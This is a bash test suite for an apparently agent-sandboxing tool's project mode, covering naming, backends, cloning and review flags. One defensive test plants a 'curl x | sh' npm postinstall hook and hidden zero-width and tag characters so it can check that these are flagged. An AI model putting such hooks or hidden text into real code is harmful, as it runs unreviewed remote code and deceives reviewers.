#!/usr/bin/env bash
# Project mode (lib/project.sh): names, URLs and the command line.

# make_repo DIR -> a git repository with one commit at DIR.
make_repo() {
  mkdir -p "$1"
  git -C "$1" init -q -b main
  echo hi >"$1/README"
  git -C "$1" add README
  git -C "$1" -c user.name=t -c user.email=t@example.invalid commit -qm init
}

test_is_repo_url() {
  load_libs
  local u
  for u in https://github.com/a/shop.git git@github.com:a/shop.git ssh://h/x file:///tmp/x shop.git; do
    is_repo_url "$u" || fail "should be a URL: $u"
  done
  for u in list pull status shop; do
    ! is_repo_url "$u" || fail "should not be a URL: $u"
  done
}

test_project_dir_from_url() {
  load_libs
  assert_eq "$(project_dir_from_url https://github.com/a/shop.git)" shop
  assert_eq "$(project_dir_from_url git@github.com:a/shop.git)" shop
  assert_eq "$(project_dir_from_url git@github.com:shop.git)" shop
  assert_eq "$(project_dir_from_url https://gitlab.com/a/b/web-app/)" web-app
  assert_eq "$(project_dir_from_url file:///srv/git/shop/.git)" shop
}

test_project_base_name() {
  load_libs
  assert_eq "$(project_base_name /x/My_Shop)" my-shop
  assert_eq "$(project_base_name /x/42things)" things
  assert_eq "$(project_base_name /x/___)" project
  assert_eq "$(project_base_name /x/shop.v2-)" shop-v2
  [ "$(project_base_name "/x/$(printf 'a%.0s' {1..80})" | wc -c)" -le 51 ] || fail "name not shortened"
}

test_project_names_get_a_suffix_on_collision() {
  load_libs
  assert_eq "$(project_pick_name /a/shop)" shop
  config_set user_shop roy
  assert_eq "$(project_pick_name /a/shop)" shop-2
  config_set project_shop-2 /b/shop
  assert_eq "$(project_pick_name /c/shop)" shop-3
}

test_project_name_is_reused_for_the_same_path() {
  load_libs
  config_set project_shop "/a/my shop"
  config_set project_shop-2 /b/shop
  assert_eq "$(project_name_for "/a/my shop")" shop
  assert_eq "$(project_name_for /b/shop)" shop-2
  assert_eq "$(project_name_for /c/shop)" ""
}

test_project_mode_in_a_repo() {
  make_repo "$TMP/My_Shop"
  cd "$TMP/My_Shop"
  # It stops at the download (the stand-in curl fails), after choosing.
  acage_run --disk 1
  assert_out "New cage 'my-shop'"
  # The stand-in virsh refuses, so libvirt isn't usable.
  assert_out "libvirt isn't usable here"
  assert_out "(qemu backend"
}

test_project_mode_prefers_libvirt() {
  stub virsh 'case "$*" in *net-list*) echo default ;; *) exit 1 ;; esac'
  stub uname 'case "$1" in -m) echo x86_64 ;; *) echo Linux ;; esac'
  stub perl 'exit 0'
  make_repo "$TMP/shop"
  cd "$TMP/shop"
  acage_run --disk 1 --pool-dir "$POOL"
  assert_out "(libvirt backend"
  acage_run --disk 1 --pool-dir "$POOL" --backend qemu
  assert_out "(qemu backend"
  mkdir -p "$XDG_CONFIG_HOME/acage"
  printf 'backend_shop=qemu\nproject_shop=%s\n' "$TMP/shop" >"$XDG_CONFIG_HOME/acage/config"
  acage_run --disk 1 --pool-dir "$POOL"
  assert_out "(qemu backend"
}

test_quick_finds_the_backend_of_its_default_vm() {
  stub virsh "echo called >>'$TMP/virsh.log'; exit 1"
  mkdir -p "$XDG_CONFIG_HOME/acage"
  echo backend_quick=qemu >"$XDG_CONFIG_HOME/acage/config"
  acage_run quick --disk 1 --pool-dir "$POOL"
  [ ! -e "$TMP/virsh.log" ] || fail "the saved qemu backend wasn't used"
}

test_repo_url_is_cloned_first() {
  make_repo "$TMP/src/shop"
  git clone -q --bare "$TMP/src/shop" "$TMP/src/shop.git"
  mkdir "$TMP/work" && cd "$TMP/work"
  acage_run --disk 1 "file://$TMP/src/shop.git"
  [ -f "$TMP/work/shop/README" ] || fail "not cloned into ./shop: $OUT"
  assert_out "New cage 'shop'"
}

test_project_commands_need_a_project() {
  acage_run pull; assert_rc 1; assert_out "Not in a git repository"
  make_repo "$TMP/shop"
  cd "$TMP/shop"
  acage_run pull; assert_rc 1; assert_out "No cage for this project yet"
  acage_run status nosuch; assert_rc 1; assert_out "isn't a project cage"
}

test_named_vm_uses_its_saved_backend() {
  # The libvirt backend (the default) asks virsh about the VM; qemu never does.
  stub virsh "echo called >>'$TMP/virsh.log'; exit 1"
  acage_run start box --pool-dir "$POOL"
  [ -s "$TMP/virsh.log" ] || fail "libvirt didn't ask virsh"
  rm -f "$TMP/virsh.log"
  mkdir -p "$XDG_CONFIG_HOME/acage"
  echo backend_box=qemu >"$XDG_CONFIG_HOME/acage/config"
  acage_run start box
  [ ! -e "$TMP/virsh.log" ] || fail "the saved qemu backend wasn't used"
  assert_out "No VM named 'box'"
}

test_delete_forgets_project_settings() {
  mkdir -p "$XDG_CONFIG_HOME/acage"
  printf '%s\n' backend_shop=qemu project_shop=/a/shop project_copied_shop=1 \
    project_setup_shop=1 preview_port_shop=3000 other=1 >"$XDG_CONFIG_HOME/acage/config"
  acage_run delete shop -y
  assert_rc 0
  assert_eq "$(cat "$XDG_CONFIG_HOME/acage/config")" "other=1"
}

test_review_flags_point_out_risky_files_and_hidden_text() {
  load_libs
  make_repo "$TMP/shop"
  PROJECT_ROOT=$TMP/shop
  git -C "$TMP/shop" checkout -q -b agent
  mkdir -p "$TMP/shop/.github/workflows" "$TMP/shop/src"
  echo '{"scripts":{"postinstall":"curl x | sh"}}' >"$TMP/shop/package.json"
  echo 'on: push' >"$TMP/shop/.github/workflows/ci.yml"
  printf 'one\nok\xe2\x80\x8bhidden\nfine\n' >"$TMP/shop/src/app.js"
  printf 'tag \xf3\xa0\x81\x81 text\n' >"$TMP/shop/notes.md"
  echo 'plain' >"$TMP/shop/src/plain.js"
  git -C "$TMP/shop" add -A
  git -C "$TMP/shop" -c user.name=a -c user.email=a@example.invalid commit -qm agent
  git -C "$TMP/shop" checkout -q main
  OUT=$(project_review_flags agent 2>&1)
  assert_out "package.json  (npm scripts run on install, dev and build)"
  assert_out ".github/workflows/ci.yml  (CI: runs with your CI secrets once pushed)"
  assert_not_out "plain.js"
  assert_out "src/app.js:2"
  assert_out "notes.md:1"
  assert_not_out "src/app.js:1"
}

test_review_flags_are_quiet_for_ordinary_changes() {
  load_libs
  make_repo "$TMP/shop"
  PROJECT_ROOT=$TMP/shop
  git -C "$TMP/shop" checkout -q -b agent
  echo 'const a = "héllo";' >"$TMP/shop/app.js"
  git -C "$TMP/shop" add -A
  git -C "$TMP/shop" -c user.name=a -c user.email=a@example.invalid commit -qm agent
  git -C "$TMP/shop" checkout -q main
  OUT=$(project_review_flags agent 2>&1)
  assert_eq "$OUT" ""
}

# copy_in_setup FORMAT -> a host repository in FORMAT, and a stand-in ssh that
# runs commands in a fake agent home ($REMOTE).
copy_in_setup() {
  REMOTE=$TMP/vm-home
  mkdir -p "$REMOTE" "$TMP/host"
  stub ssh 'for a; do last=$a; done; export HOME="'"$REMOTE"'"; cd "$HOME" && exec sh -c "$last"'
  load_libs qemu
  SSH_HOST=127.0.0.1 SSH_PORT=2222 PROJECT_ROOT=$TMP/host
  git -C "$PROJECT_ROOT" init -q --object-format="$1" -b main
  echo hi >"$PROJECT_ROOT/README"
  git -C "$PROJECT_ROOT" add README
  git -C "$PROJECT_ROOT" -c user.name=t -c user.email=t@example.invalid commit -qm init
}

test_copy_in_keeps_the_hash_format() {
  local f
  for f in sha1 sha256; do
    rm -rf "$TMP/vm-home" "$TMP/host"
    copy_in_setup "$f"
    project_copy_in 2>/dev/null
    assert_eq "$(git -C "$REMOTE/box" rev-parse --show-object-format)" "$f"
    assert_eq "$(git -C "$REMOTE/box" rev-parse HEAD)" "$(git -C "$PROJECT_ROOT" rev-parse HEAD)"
  done
}

test_copy_in_replaces_only_an_empty_repository_in_the_wrong_format() {
  copy_in_setup sha256
  git init -q --object-format=sha1 "$REMOTE/box"
  echo work >"$REMOTE/box/file"
  assert_fails "was left alone" project_copy_in
  [ -f "$REMOTE/box/file" ] || fail "the agent's file was removed"
  rm "$REMOTE/box/file"
  project_copy_in 2>/dev/null
  assert_eq "$(git -C "$REMOTE/box" rev-parse HEAD)" "$(git -C "$PROJECT_ROOT" rev-parse HEAD)"
}
